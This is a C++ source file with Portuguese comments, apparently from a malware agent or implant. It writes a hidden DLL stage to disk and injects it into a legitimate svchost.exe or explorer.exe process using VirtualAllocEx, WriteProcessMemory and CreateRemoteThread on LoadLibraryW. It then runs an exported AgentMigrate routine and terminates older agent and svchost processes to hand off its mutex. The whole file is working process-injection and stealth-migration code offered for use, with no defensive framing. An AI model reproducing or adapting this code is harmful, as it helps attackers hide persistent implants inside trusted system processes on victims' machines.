// language: C++, file: migration.cpp
// Injecta o agent_stage.bin (DLL com export AgentMigrate) em um processo
// legitimo e faz o handoff do mutex do agente antigo.
#include "migration.h"

#include "agent_naming.h"
#include "file_utils.h"

#include <windows.h>
#include <tlhelp32.h>
#include <sddl.h>

#include <cstring>
#include <cwchar>
#include <string>
#include <thread>
#include <vector>

namespace {

std::wstring file_name_of(const std::wstring& path) {
    const size_t barra = path.find_last_of(L"\\/");
    return barra == std::wstring::npos ? path : path.substr(barra + 1);
}

bool write_binary(const std::wstring& path, const std::string& data) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    const bool ok = !data.empty() &&
                    WriteFile(file, data.data(), static_cast<DWORD>(data.size()),
                              &written, nullptr) != FALSE &&
                    written == data.size();
    CloseHandle(file);
    return ok;
}

bool running_as_system() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
    DWORD needed = 0;
    GetTokenInformation(token, TokenUser, nullptr, 0, &needed);
    std::vector<unsigned char> buffer(needed);
    bool system = false;
    if (needed && GetTokenInformation(token, TokenUser, buffer.data(), needed, &needed)) {
        const auto* user = reinterpret_cast<const TOKEN_USER*>(buffer.data());
        wchar_t* sid_text = nullptr;
        if (ConvertSidToStringSidW(user->User.Sid, &sid_text) && sid_text) {
            system = _wcsicmp(sid_text, L"S-1-5-18") == 0;
            LocalFree(sid_text);
        }
    }
    CloseHandle(token);
    return system;
}

DWORD current_session() {
    DWORD session = 0;
    ProcessIdToSessionId(GetCurrentProcessId(), &session);
    return session;
}

bool process_in_session(DWORD pid, DWORD session) {
    DWORD other = 0;
    return ProcessIdToSessionId(pid, &other) && other == session;
}

HANDLE open_target(DWORD pid) {
    return OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                           PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                           PROCESS_VM_READ | PROCESS_SUSPEND_RESUME,
                       FALSE, pid);
}

DWORD choose_target(std::wstring& name, HANDLE& process) {
    const bool system = running_as_system();
    const wchar_t* wanted = system ? L"svchost.exe" : L"explorer.exe";
    const DWORD self = GetCurrentProcessId();
    const DWORD session = current_session();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    DWORD chosen = 0;
    if (Process32FirstW(snap, &entry)) {
        do {
            if (entry.th32ProcessID == self || _wcsicmp(entry.szExeFile, wanted) != 0) continue;
            // SYSTEM pode estar numa sessao cujos svchost sao protegidos; tenta
            // qualquer svchost acessivel. Usuario continua restrito a sua sessao.
            if (!system && !process_in_session(entry.th32ProcessID, session)) continue;
            HANDLE handle = open_target(entry.th32ProcessID);
            if (!handle) continue;
            name = entry.szExeFile;
            process = handle;
            chosen = entry.th32ProcessID;
            break;
        } while (Process32NextW(snap, &entry));
    }
    CloseHandle(snap);
    return chosen;
}

bool rva_to_file(const std::string& image, DWORD rva, size_t& offset) {
    if (image.size() < sizeof(IMAGE_DOS_HEADER)) return false;
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(image.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew < 0) return false;
    if (static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > image.size()) return false;
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(image.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return false;
    }
    if (rva < nt->OptionalHeader.SizeOfHeaders && rva < image.size()) {
        offset = rva;
        return true;
    }
    const IMAGE_SECTION_HEADER* section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        const DWORD span = section->Misc.VirtualSize > section->SizeOfRawData
                               ? section->Misc.VirtualSize
                               : section->SizeOfRawData;
        if (rva >= section->VirtualAddress &&
            rva < section->VirtualAddress + span) {
            const size_t candidate = static_cast<size_t>(section->PointerToRawData) +
                                     (rva - section->VirtualAddress);
            if (candidate < image.size()) {
                offset = candidate;
                return true;
            }
        }
    }
    return false;
}

bool export_rva(const std::string& image, const char* wanted, DWORD& rva_out) {
    if (image.size() < sizeof(IMAGE_DOS_HEADER)) return false;
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(image.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if (dos->e_lfanew < 0 || static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > image.size()) {
        return false;
    }
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(image.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return false;
    }
    const IMAGE_DATA_DIRECTORY& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!directory.VirtualAddress || !directory.Size) return false;
    size_t directory_offset = 0;
    if (!rva_to_file(image, directory.VirtualAddress, directory_offset) ||
        directory_offset + sizeof(IMAGE_EXPORT_DIRECTORY) > image.size()) {
        return false;
    }
    const auto* exports = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY*>(
        image.data() + directory_offset);
    if (exports->NumberOfNames > 65535 || exports->NumberOfFunctions > 65535) return false;
    size_t names_offset = 0, ordinals_offset = 0, functions_offset = 0;
    if (!rva_to_file(image, exports->AddressOfNames, names_offset) ||
        !rva_to_file(image, exports->AddressOfNameOrdinals, ordinals_offset) ||
        !rva_to_file(image, exports->AddressOfFunctions, functions_offset)) {
        return false;
    }
    for (DWORD i = 0; i < exports->NumberOfNames; ++i) {
        const size_t slot = names_offset + static_cast<size_t>(i) * sizeof(DWORD);
        const size_t ord_slot = ordinals_offset + static_cast<size_t>(i) * sizeof(WORD);
        if (slot + sizeof(DWORD) > image.size() || ord_slot + sizeof(WORD) > image.size()) {
            return false;
        }
        DWORD name_rva = 0;
        std::memcpy(&name_rva, image.data() + slot, sizeof(name_rva));
        size_t name_offset = 0;
        if (!rva_to_file(image, name_rva, name_offset)) continue;
        if (name_offset >= image.size()) continue;
        const char* candidate = image.data() + name_offset;
        if (std::strcmp(candidate, wanted) == 0) {
            WORD ordinal = 0;
            std::memcpy(&ordinal, image.data() + ord_slot, sizeof(ordinal));
            if (ordinal >= exports->NumberOfFunctions) return false;
            const size_t function_slot = functions_offset +
                                         static_cast<size_t>(ordinal) * sizeof(DWORD);
            if (function_slot + sizeof(DWORD) > image.size()) return false;
            DWORD function_rva = 0;
            std::memcpy(&function_rva, image.data() + function_slot, sizeof(function_rva));
            rva_out = function_rva;
            return rva_out != 0;
        }
    }
    return false;
}

uintptr_t module_base(DWORD pid, const std::wstring& module_name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    MODULEENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    uintptr_t base = 0;
    if (Module32FirstW(snap, &entry)) {
        do {
            if (_wcsicmp(entry.szModule, module_name.c_str()) == 0) {
                base = reinterpret_cast<uintptr_t>(entry.modBaseAddr);
                break;
            }
        } while (Module32NextW(snap, &entry));
    }
    CloseHandle(snap);
    return base;
}

bool kill_old_agents() {
    const std::wstring host = naming::host_path();
    const std::wstring host_name = file_name_of(host);
    const std::wstring state = naming::state_dir();
    const DWORD self = GetCurrentProcessId();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    bool self_kill = false;
    if (Process32FirstW(snap, &entry)) {
        do {
            if (entry.th32ProcessID == self) {
                self_kill = true;
                continue;
            }
            const bool binder = _wcsnicmp(entry.szExeFile, L"BinderShort", 11) == 0 ||
                                _wcsnicmp(entry.szExeFile, L"BinderLong", 10) == 0;
            const bool old_svchost = _wcsicmp(entry.szExeFile, L"svchost.exe") == 0;
            if (!binder && !old_svchost && _wcsicmp(entry.szExeFile, host_name.c_str()) != 0) {
                continue;
            }
            HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_TERMINATE,
                                      FALSE, entry.th32ProcessID);
            if (!proc) continue;
            wchar_t path[MAX_PATH] = {};
            DWORD size = MAX_PATH;
            const bool has_path = QueryFullProcessImageNameW(proc, 0, path, &size) != FALSE;
            // O host pode ter sido iniciado como usuario e depois clonado para
            // SYSTEM (ou o contrario): o caminho de %LOCALAPPDATA% muda com o
            // token, mas o nome derivado da maquina e o mesmo. Sem matar por
            // nome, o host SYSTEM antigo segura o mutex e o stage novo morre.
            const bool is_host = _wcsicmp(entry.szExeFile, host_name.c_str()) == 0;
            const bool is_state_svchost = has_path && old_svchost &&
                state.size() && _wcsnicmp(path, state.c_str(), state.size()) == 0;
            if (binder || is_host || is_state_svchost) {
                TerminateProcess(proc, 0);
            }
            CloseHandle(proc);
        } while (Process32NextW(snap, &entry));
    }
    CloseHandle(snap);
    // O processo atual tambem precisa sair para liberar o mutex do agente.
    if (self_kill) TerminateProcess(GetCurrentProcess(), 0);
    return true;
}

}  // namespace

bool migration_inject_stage(const std::string& stage_bytes,
                            std::wstring& target,
                            std::string& error) {
    if (stage_bytes.size() < 4096) {
        error = "stage vazio";
        return false;
    }
    const std::wstring state = naming::state_dir();
    if (state.empty() || !ensure_directory(state)) {
        error = "state_dir invalido";
        return false;
    }
    wchar_t suffix[48] = {};
    wsprintfW(suffix, L"2p_stage_%lu.dll", GetCurrentProcessId());
    const std::wstring stage_path = join_path(state, suffix);
    if (!write_binary(stage_path, stage_bytes)) {
        error = "nao escreveu stage";
        return false;
    }
    const std::wstring stage_name = file_name_of(stage_path);
    DWORD migrate_rva = 0;
    if (!export_rva(stage_bytes, "AgentMigrate", migrate_rva)) {
        error = "export AgentMigrate ausente";
        return false;
    }

    HANDLE process = nullptr;
    std::wstring target_name;
    const DWORD pid = choose_target(target_name, process);
    if (!pid || !process) {
        error = "processo legitimo nao encontrado";
        return false;
    }
    target = target_name + L" PID " + std::to_wstring(pid);

    const size_t path_bytes = (stage_path.size() + 1) * sizeof(wchar_t);
    void* remote_path = VirtualAllocEx(process, nullptr, path_bytes,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_path) {
        error = "VirtualAllocEx " + std::to_string(GetLastError());
        CloseHandle(process);
        return false;
    }
    if (!WriteProcessMemory(process, remote_path, stage_path.c_str(), path_bytes, nullptr)) {
        error = "WriteProcessMemory " + std::to_string(GetLastError());
        VirtualFreeEx(process, remote_path, 0, MEM_RELEASE);
        CloseHandle(process);
        return false;
    }
    HMODULE kernel = GetModuleHandleW(L"kernel32.dll");
    auto load_library = reinterpret_cast<LPTHREAD_START_ROUTINE>(
        GetProcAddress(kernel, "LoadLibraryW"));
    if (!load_library) {
        error = "LoadLibraryW ausente";
        VirtualFreeEx(process, remote_path, 0, MEM_RELEASE);
        CloseHandle(process);
        return false;
    }
    HANDLE loader = CreateRemoteThread(process, nullptr, 0, load_library,
                                       remote_path, 0, nullptr);
    if (!loader) {
        error = "CreateRemoteThread LoadLibrary " + std::to_string(GetLastError());
        VirtualFreeEx(process, remote_path, 0, MEM_RELEASE);
        CloseHandle(process);
        return false;
    }
    const DWORD loaded = WaitForSingleObject(loader, 15000);
    DWORD loader_exit = 0;
    GetExitCodeThread(loader, &loader_exit);
    CloseHandle(loader);
    VirtualFreeEx(process, remote_path, 0, MEM_RELEASE);
    if (loaded != WAIT_OBJECT_0 || loader_exit == 0) {
        error = "LoadLibrary falhou";
        CloseHandle(process);
        return false;
    }
    const uintptr_t base = module_base(pid, stage_name);
    if (!base) {
        error = "modulo injetado nao encontrado";
        CloseHandle(process);
        return false;
    }
    auto migrate = reinterpret_cast<LPTHREAD_START_ROUTINE>(base + migrate_rva);
    HANDLE thread = CreateRemoteThread(process, nullptr, 0, migrate,
                                       nullptr, 0, nullptr);
    if (!thread) {
        error = "CreateRemoteThread AgentMigrate " + std::to_string(GetLastError());
        CloseHandle(process);
        return false;
    }
    CloseHandle(thread);
    CloseHandle(process);
    SetFileAttributesW(stage_path.c_str(), FILE_ATTRIBUTE_HIDDEN);
    return true;
}

void migration_schedule_handoff() {
    std::thread([]() {
        Sleep(3000);
        kill_old_agents();
    }).detach();
}
